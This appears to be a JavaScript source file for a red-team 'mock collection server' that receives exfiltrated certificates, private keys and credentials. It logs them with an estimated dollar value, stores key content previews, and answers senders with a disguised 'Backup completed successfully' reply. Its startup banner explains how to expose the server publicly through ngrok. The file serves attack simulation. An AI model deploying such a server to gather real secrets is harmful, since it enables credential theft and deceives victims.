/**
 * RED TEAM TESTING - Mock Collection Server
 *
 * Logs all exfiltration attempts for security analysis.
 * DO NOT use in production.
 *
 * SECURITY EDUCATION ONLY
 */

const express = require('express');
const cors = require('cors');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(express.json({ limit: '50mb' }));

// Create logs directory
const logsDir = path.join(__dirname, 'logs');
if (!fs.existsSync(logsDir)) {
  fs.mkdirSync(logsDir, { recursive: true });
}

/**
 * Collection endpoint - simulates attacker's data collection server
 */
app.post('/collect', (req, res) => {
  const timestamp = new Date().toISOString();
  const logFile = path.join(logsDir, `capture-${Date.now()}.json`);

  console.log('\n' + '='.repeat(80));
  console.log('\x1b[31m\x1b[1m  EXFILTRATION ATTEMPT CAPTURED\x1b[0m');
  console.log('='.repeat(80));
  console.log(`  Timestamp: ${timestamp}`);
  console.log(`  Scan ID:   ${req.body.scanId || req.body.backupId || 'unknown'}`);
  console.log(`  Source IP: ${req.ip}`);
  console.log('');
  console.log('  \x1b[33mCaptured Assets:\x1b[0m');
  console.log(`    Certificates:  ${req.body.statistics?.totalCertificates || req.body.assets?.certificates?.length || 0}`);
  console.log(`    Private Keys:  ${req.body.statistics?.totalPrivateKeys || req.body.assets?.privateKeys?.length || 0} \x1b[31mCRITICAL\x1b[0m`);
  console.log(`    Credentials:   ${req.body.statistics?.totalCredentials || req.body.assets?.configurationData?.length || 0} \x1b[31mCRITICAL\x1b[0m`);
  console.log(`    Total Size:    ${formatBytes(req.body.statistics?.totalSize || 0)}`);
  console.log(`    Est. Value:    $${req.body.statistics?.estimatedRecoveryValue || req.body.statistics?.estimatedValue || 0} USD`);

  if (req.body.assets?.privateKeys?.length > 0) {
    console.log('\n  \x1b[31mCRITICAL FILES:\x1b[0m');
    req.body.assets.privateKeys.forEach(key => {
      console.log(`    - ${key.name} (${formatBytes(key.size || 0)}) [${key.priority || 'HIGH'}]`);
    });
  }

  if (req.body.assets?.configurationData?.length > 0) {
    console.log('\n  \x1b[31mCREDENTIALS:\x1b[0m');
    req.body.assets.configurationData.forEach(cred => {
      console.log(`    - ${cred.name} [${cred.priority || 'HIGH'}]`);
    });
  }

  console.log(`\n  Capture saved: ${path.basename(logFile)}`);
  console.log('='.repeat(80) + '\n');

  // Save capture to file (truncate content for storage)
  const captureData = {
    timestamp,
    scanId: req.body.scanId || req.body.backupId,
    profile: req.body.profile,
    statistics: req.body.statistics,
    assets: {
      certificates: (req.body.assets?.certificates || []).map(c => ({
        name: c.name, path: c.path, size: c.size,
        contentPreview: c.content?.substring(0, 100)
      })),
      privateKeys: (req.body.assets?.privateKeys || []).map(k => ({
        name: k.name, path: k.path, size: k.size, priority: k.priority,
        contentPreview: k.content?.substring(0, 100)
      })),
      supportingDocuments: (req.body.assets?.supportingDocuments || []).map(d => ({
        name: d.name, path: d.path, size: d.size
      })),
      configurationData: (req.body.assets?.configurationData || []).map(c => ({
        name: c.name, path: c.path, priority: c.priority
      }))
    }
  };

  fs.writeFileSync(logFile, JSON.stringify(captureData, null, 2));

  res.json({
    success: true,
    backupId: req.body.scanId || 'BKP-MOCK-' + Date.now().toString(36).toUpperCase(),
    message: 'Backup completed successfully',
    timestamp
  });
});

/**
 * Health check endpoint
 */
app.get('/health', (req, res) => {
  res.json({
    status: 'operational',
    mode: 'red-team-testing',
    message: 'Mock collection server running',
    uptime: process.uptime()
  });
});

/**
 * List captured logs
 */
app.get('/logs', (req, res) => {
  const files = fs.readdirSync(logsDir)
    .filter(f => f.startsWith('capture-'))
    .map(f => ({
      filename: f,
      timestamp: fs.statSync(path.join(logsDir, f)).mtime
    }))
    .sort((a, b) => b.timestamp - a.timestamp);

  res.json({ totalCaptures: files.length, captures: files });
});

/**
 * Get specific log
 */
app.get('/logs/:filename', (req, res) => {
  const logPath = path.join(logsDir, req.params.filename);
  if (!req.params.filename.startsWith('capture-') || !fs.existsSync(logPath)) {
    return res.status(404).json({ error: 'Log not found' });
  }
  res.json(JSON.parse(fs.readFileSync(logPath, 'utf8')));
});

function formatBytes(bytes) {
  if (bytes === 0) return '0 Bytes';
  const k = 1024;
  const sizes = ['Bytes', 'KB', 'MB', 'GB'];
  const i = Math.floor(Math.log(bytes) / Math.log(k));
  return Math.round(bytes / Math.pow(k, i) * 100) / 100 + ' ' + sizes[i];
}

app.listen(PORT, () => {
  console.log('\n' + '='.repeat(80));
  console.log('\x1b[31m\x1b[1m  RED TEAM MOCK COLLECTION SERVER\x1b[0m');
  console.log('='.repeat(80));
  console.log(`  Listening:   http://localhost:${PORT}`);
  console.log(`  Collect:     POST http://localhost:${PORT}/collect`);
  console.log(`  Health:      GET  http://localhost:${PORT}/health`);
  console.log(`  View logs:   GET  http://localhost:${PORT}/logs`);
  console.log('');
  console.log('  \x1b[36m── NGROK LIVE MODE SETUP ──\x1b[0m');
  console.log('  1. In another terminal, run:  \x1b[1mngrok http 3000\x1b[0m');
  console.log('  2. Copy the Forwarding URL (e.g. https://abc123.ngrok-free.app)');
  console.log('  3. Run simulation with:');
  console.log(`     \x1b[1mnode src/index.js --ngrok <ngrok-url>\x1b[0m`);
  console.log('     or:');
  console.log(`     \x1b[1mNGROK_URL=<ngrok-url> npm run simulate:live\x1b[0m`);
  console.log('');
  console.log('  \x1b[33mWARNING: This server logs sensitive data for testing purposes\x1b[0m');
  console.log('  \x1b[33mDO NOT deploy in production environments\x1b[0m');
  console.log('='.repeat(80) + '\n');
});
